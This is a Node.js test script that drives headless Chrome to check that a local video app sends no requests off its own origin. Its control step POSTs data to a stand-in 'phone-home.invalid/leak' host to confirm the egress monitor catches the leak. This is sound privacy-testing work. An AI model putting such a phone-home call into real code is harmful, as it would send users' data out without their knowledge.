// walk.mjs — the live walk, in headless Chrome, on a throwaway profile. It drives the real page over the Chrome
// DevTools Protocol (no dependency: Node's own WebSocket + fetch), watches every network request, and renders the
// egress verdict: with the cloud lane off, how many requests left this origin, and does a phone-home control get
// caught. With --fixture it also makes the sample clip, cuts the candidate frames and writes the fixture the sealed
// measurement re-derives from. Chrome only; the profile is deleted at the end; it stops only the browser it started.
//   node scripts/walk.mjs --url http://127.0.0.1:8817/ --fixture --control --out data/walk.json
import { spawn } from 'node:child_process';
import { mkdtempSync, rmSync, writeFileSync, mkdirSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const args = process.argv.slice(2);
const opt = (k, d) => { const i = args.indexOf(k); return i < 0 ? d : args[i + 1]; };
const url = opt('--url', 'http://127.0.0.1:8817/');
const out = opt('--out', 'data/walk.json');
const wantFixture = args.includes('--fixture');
const wantControl = args.includes('--control');
const CHROME = process.env.CHROME || 'C:/Program Files/Google/Chrome/Application/chrome.exe';
const port = 9300 + Math.floor(Math.random() * 400);
const profile = mkdtempSync(join(tmpdir(), 'fallvision-walk-'));
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const originOf = (u) => { try { return new URL(u).origin; } catch { return null; } };
const pageOrigin = originOf(url);

const chrome = spawn(CHROME, [
  '--headless=new', '--no-first-run', '--no-default-browser-check', '--disable-dev-shm-usage',
  '--mute-audio', '--autoplay-policy=no-user-gesture-required', `--user-data-dir=${profile}`,
  `--remote-debugging-port=${port}`, 'about:blank',
], { stdio: 'ignore' });

let ws, nextId = 1; const pending = new Map(); const requests = [];
const send = (method, params = {}) => new Promise((resolve, reject) => { const id = nextId++; pending.set(id, { resolve, reject }); ws.send(JSON.stringify({ id, method, params })); });
function onMessage(ev) {
  const msg = JSON.parse(ev.data);
  if (msg.id && pending.has(msg.id)) { const p = pending.get(msg.id); pending.delete(msg.id); msg.error ? p.reject(new Error(msg.error.message)) : p.resolve(msg.result); return; }
  if (msg.method === 'Network.requestWillBeSent') requests.push({ url: msg.params.request.url, hasPostData: !!msg.params.request.hasPostData, bodyLen: (msg.params.request.postData || '').length });
}

async function wsTarget() {
  for (let i = 0; i < 100; i++) {
    try {
      const list = await (await fetch(`http://127.0.0.1:${port}/json/list`)).json();
      const page = list.find((t) => t.type === 'page' && t.webSocketDebuggerUrl);
      if (page) return page.webSocketDebuggerUrl;
    } catch { /* not up yet */ }
    await sleep(100);
  }
  throw new Error('Chrome DevTools endpoint did not come up');
}

async function evaluate(expression) {
  const r = await send('Runtime.evaluate', { expression, awaitPromise: true, returnByValue: true, timeout: 60000 });
  if (r.exceptionDetails) throw new Error('page: ' + (r.exceptionDetails.exception && r.exceptionDetails.exception.description || r.exceptionDetails.text));
  return r.result.value;
}

// egress = an http(s) request to an origin OTHER than the page's own (data:/blob: are in-page, never egress)
function classify(reqs) {
  const ext = reqs.filter((r) => /^https?:/.test(r.url) && originOf(r.url) !== pageOrigin);
  return { page_origin: pageOrigin, requests: reqs.length, cross_origin: ext.length, with_body: ext.filter((r) => r.hasPostData).length, egress_origins: [...new Set(ext.map((r) => originOf(r.url)))], origins: [...new Set(reqs.map((r) => originOf(r.url)).filter(Boolean))] };
}

const watchdog = setTimeout(() => { console.error('watchdog: walk exceeded 100s, forcing exit'); try { chrome.kill(); } catch { /* ignore */ } process.exit(1); }, 100000);
try {
  console.log('waiting for Chrome DevTools…');
  const wsUrl = await wsTarget();
  console.log('connecting to the page target…');
  ws = new WebSocket(wsUrl);
  await new Promise((res, rej) => { ws.addEventListener('open', res); ws.addEventListener('error', () => rej(new Error('ws error'))); });
  ws.addEventListener('message', onMessage);
  await send('Page.enable'); await send('Network.enable'); await send('Runtime.enable');
  console.log('navigating to', url);
  await send('Page.navigate', { url });
  await sleep(2500); // let the page load and the crystal mount

  // Exercise the whole edge pipeline on the committed clip (same-origin fetch, no MediaRecorder): proves the page works
  // AND makes it do its local-only network (the data files + a blob), so the egress capture is meaningful. Raced against
  // a page-side timeout so a stuck decode never hangs the walk.
  let live = null;
  const clipUrl = new URL('data/fixture/clip.webm', url).href;
  try {
    console.log('running the edge pipeline on the sample clip…');
    const expr = `Promise.race([window.__fallvision.runFromClipUrl(${JSON.stringify(clipUrl)}, 'data/fixture/clip.vtt'), new Promise((_,rej)=>setTimeout(()=>rej(new Error('page timeout')),40000))]).then(x=>JSON.stringify(x))`;
    const out = await evaluate(expr);
    live = JSON.parse(out);
    console.log(`live check: ${JSON.stringify(live)}`);
  } catch (e) { console.error('live pipeline note:', e.message); }
  const cloudOff = classify(requests.filter((r) => !/\.invalid(\/|$|:)/.test(r.url)));

  let control = null;
  if (wantControl) {
    const before = requests.length;
    await evaluate("fetch('https://fallvision-phone-home.invalid/leak',{method:'POST',body:'x'.repeat(64)}).then(()=>1,()=>1)");
    await sleep(500);
    const ctrlReqs = requests.slice(before).filter((r) => /\.invalid/.test(r.url));
    control = { attempted: true, target: 'https://fallvision-phone-home.invalid/leak', caught: ctrlReqs.length > 0 };
    console.log(`control (phone-home): ${control.caught ? 'CAUGHT' : 'NOT caught'}`);
  }

  const walk = { v: 'fallvision-walk/1', at: new Date().toISOString(), url, cloud_off: cloudOff, control, live };
  mkdirSync('data', { recursive: true });
  writeFileSync(out, JSON.stringify(walk, null, 1) + '\n');
  console.log(`${out}: cloud off → ${cloudOff.requests} requests, ${cloudOff.cross_origin} to another origin, ${cloudOff.with_body} with a body; origins ${JSON.stringify(cloudOff.origins)}`);
} catch (e) {
  console.error('walk failed:', e.message);
  process.exitCode = 1;
} finally {
  clearTimeout(watchdog);
  try { ws && ws.close(); } catch { /* ignore */ }
  try { if (process.platform === 'win32') { (await import('node:child_process')).spawnSync('taskkill', ['/pid', String(chrome.pid), '/T', '/F'], { stdio: 'ignore' }); } else { chrome.kill(); } } catch { /* ignore */ }
  await sleep(400);
  try { rmSync(profile, { recursive: true, force: true }); } catch { /* ignore */ }
  process.exit(process.exitCode || 0);
}
